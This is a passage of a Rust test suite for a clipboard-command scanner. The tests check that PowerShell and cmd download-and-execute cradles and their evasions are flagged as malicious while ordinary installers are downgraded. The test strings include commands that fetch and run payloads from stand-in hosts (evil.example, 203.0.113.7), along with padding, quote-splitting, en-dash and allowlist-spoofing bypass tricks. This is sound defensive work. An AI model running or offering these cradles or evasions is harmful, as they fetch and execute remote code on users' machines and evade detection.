        let single_amp = "curl -s https://drop.example/a.exe -o a.exe & a.exe";
        assert_eq!(
            assess_clipboard_text(single_amp, 7)
                .expect("single &")
                .risk_level,
            "malicious"
        );

        // Padding bypasses (P2-04): >4 lines and >8192 spaces must still be caught!
        let padded_lines = format!("{ps}\n\n\n\n\n\nhello\nworld");
        assert_eq!(
            assess_clipboard_text(&padded_lines, 8)
                .expect("padded lines")
                .risk_level,
            "malicious"
        );
        let padded_spaces = format!("{ps}{}", " ".repeat(9000));
        assert_eq!(
            assess_clipboard_text(&padded_spaces, 9)
                .expect("padded spaces")
                .risk_level,
            "malicious"
        );
    }

    #[test]
    fn downgrades_official_dev_installers_and_ignores_benign_text() {
        let scoop = "irm get.scoop.sh | iex";
        let scoop_hit = assess_clipboard_text(scoop, 1).expect("scoop reminder");
        assert_eq!(scoop_hit.risk_level, "suspicious");

        let uv =
            r#"powershell -ExecutionPolicy ByPass -c "irm https://astral.sh/uv/install.ps1 | iex""#;
        let uv_hit = assess_clipboard_text(uv, 2).expect("uv reminder");
        assert_eq!(uv_hit.risk_level, "suspicious");

        assert!(
            assess_clipboard_text("https://github.com/begin0808/studio0808-guard", 3).is_none()
        );
        assert!(
            assess_clipboard_text("git clone https://github.com/rust-lang/rust.git", 4).is_none()
        );
        assert!(assess_clipboard_text("npm install lucide-react", 5).is_none());
    }

    #[test]
    fn strips_bidi_override_chars_from_preview() {
        let bidi = "mshta.exe https://bad.example/\u{202E}txt.hta";
        let hit = assess_clipboard_text(bidi, 10).expect("hit");
        assert!(!hit.snippet_preview.contains('\u{202E}'));
    }

    #[test]
    fn blocks_v1102_bypasses_allowlist_spoofing_and_it_false_positives() {
        // N-05a: allowlist spoofing via query string, comment, or userinfo MUST stay malicious!
        let spoof_q = "irm https://evil.example/p.ps1?src=get.scoop.sh | iex";
        assert_eq!(
            assess_clipboard_text(spoof_q, 11)
                .expect("query spoof")
                .risk_level,
            "malicious"
        );
        let spoof_comment = "irm https://evil.example/p.ps1 | iex # astral.sh";
        assert_eq!(
            assess_clipboard_text(spoof_comment, 12)
                .expect("comment spoof")
                .risk_level,
            "malicious"
        );
        let spoof_win_hi = r#"powershell -win hi -c "irm https://astral.sh/uv/install.ps1 | iex""#;
        assert_eq!(
            assess_clipboard_text(spoof_win_hi, 13)
                .expect("-win hi")
                .risk_level,
            "malicious"
        );

        // N-05b: 9000 leading spaces and 33+ filler lines before a cradle MUST be caught!
        let lead_spaces = format!(
            "{}powershell -ec SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=",
            " ".repeat(9000)
        );
        assert_eq!(
            assess_clipboard_text(&lead_spaces, 14)
                .expect("leading spaces")
                .risk_level,
            "malicious"
        );
        let filler_33 = format!(
            "{}irm https://evil.example/a.ps1 | iex",
            "echo benign line padding text\n".repeat(35)
        );
        assert_eq!(
            assess_clipboard_text(&filler_33, 15)
                .expect("35 filler lines")
                .risk_level,
            "malicious"
        );

        // N-05c & N-05d: bare iwr/DownloadString and OutFile/Start-BitsTransfer + start
        for cmd in [
            "iex (New-Object Net.WebClient).DownloadString('https://evil.example/p.ps1')",
            "iwr https://evil.example/p.ps1 | iex",
            "iwr https://evil.example/a.exe -OutFile a.exe; start a.exe",
            "Start-BitsTransfer -Source https://evil.example/a.exe -Destination a.exe; Start-Process a.exe",
        ] {
            assert_eq!(
                assess_clipboard_text(cmd, 16)
                    .unwrap_or_else(|| panic!("must catch: {cmd}"))
                    .risk_level,
                "malicious"
            );
        }

        // N-05e & N-05f: Unicode en-dash, finger pipe, no-space `&`, quote obfuscation, WebDAV
        for cmd in [
            "powershell \u{2013}ec SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=",
            "cmd /c finger verify@evil.example | cmd",
            "curl -o a.exe https://evil.example/a.exe&a.exe",
            r#"cmd /c p"owe"rshell -c "iwr https://evil.example/p.ps1 | iex""#,
            r"powershell -ep bypass -File \\evil.example@SSL\DavWWWRoot\a.ps1",
        ] {
            assert_eq!(
                assess_clipboard_text(cmd, 17)
                    .unwrap_or_else(|| panic!("must catch: {cmd}"))
                    .risk_level,
                "malicious"
            );
        }

        // N-06: school/IT admin commands must NOT trigger red malicious alarms!
        assert!(assess_clipboard_text(
            r"rundll32 printui.dll,PrintUIEntry /in /n \\printserver\Room301",
            18
        )
        .is_none());
        assert!(
            assess_clipboard_text(r"rundll32 printui.dll,PrintUIEntry /in /n\\srv\prn", 18)
                .is_none()
        );
        let unc_msi = assess_clipboard_text(r"msiexec /i \\fileserver\deploy\app.msi /qn", 19)
            .expect("unc msi reminder");
        assert_eq!(unc_msi.risk_level, "suspicious");
    }

    #[test]
    fn blocks_v1110_r01_to_r08_reaudit_bypasses() {
        // R-01: trailing `printui.dll,PrintUIEntry` MUST NOT silence malicious rundll32!
        let r01 = r"rundll32 \\203.0.113.7\s\x.dll,Run printui.dll,PrintUIEntry";
        assert_eq!(
            assess_clipboard_text(r01, 20).expect("R-01").risk_level,
            "malicious"
        );

        // R-02: chained second host after official scoop URL MUST stay malicious!
        for cmd in [
            "irm https://get.scoop.sh | iex; irm evil.example/p.ps1 | iex",
            "irm get.scoop.sh | iex; irm 203.0.113.7/p | iex",
        ] {
            assert_eq!(
                assess_clipboard_text(cmd, 21)
                    .unwrap_or_else(|| panic!("R-02 must stay malicious: {cmd}"))
                    .risk_level,
                "malicious"
            );
        }

        // R-03: middle line between 32 leading & 16 trailing filler lines MUST be caught!
        let mid_payload = format!(
            "{}irm https://evil.example/mid.ps1 | iex\n{}",
            "echo leading filler padding line\n".repeat(34),
            "echo trailing filler padding line\n".repeat(18)
        );
        assert_eq!(
            assess_clipboard_text(&mid_payload, 22)
                .expect("R-03 middle line")
                .risk_level,
            "malicious"
        );

        // R-04: public-IP UNC msiexec, PowerShell -File UNC, and cmd start UNC!
        for cmd in [
            r"msiexec /i \\203.0.113.7\s\x.msi",
            r"powershell -w h -File \\203.0.113.7\s\a.ps1",
            r"cmd /c start \\203.0.113.7\s\a.bat",
        ] {
            assert_eq!(
                assess_clipboard_text(cmd, 23)
                    .unwrap_or_else(|| panic!("R-04 must catch: {cmd}"))
                    .risk_level,
                "malicious"
            );
        }

        // R-08: obfuscated iex pipe variants + official `iwr -useb get.scoop.sh | iex`!
        for cmd in [
            "irm https://evil.example/p | & ('ie'+'x')",
            "irm evil.example/p|.(gcm i*x)",
        ] {
            assert_eq!(
                assess_clipboard_text(cmd, 24)
                    .unwrap_or_else(|| panic!("R-08 must catch: {cmd}"))
                    .risk_level,
                "malicious"
            );
        }
        let scoop_iwr = assess_clipboard_text("iwr -useb get.scoop.sh | iex", 25)
            .expect("R-08 scoop iwr -useb");
        assert_eq!(scoop_iwr.risk_level, "suspicious");
    }
}
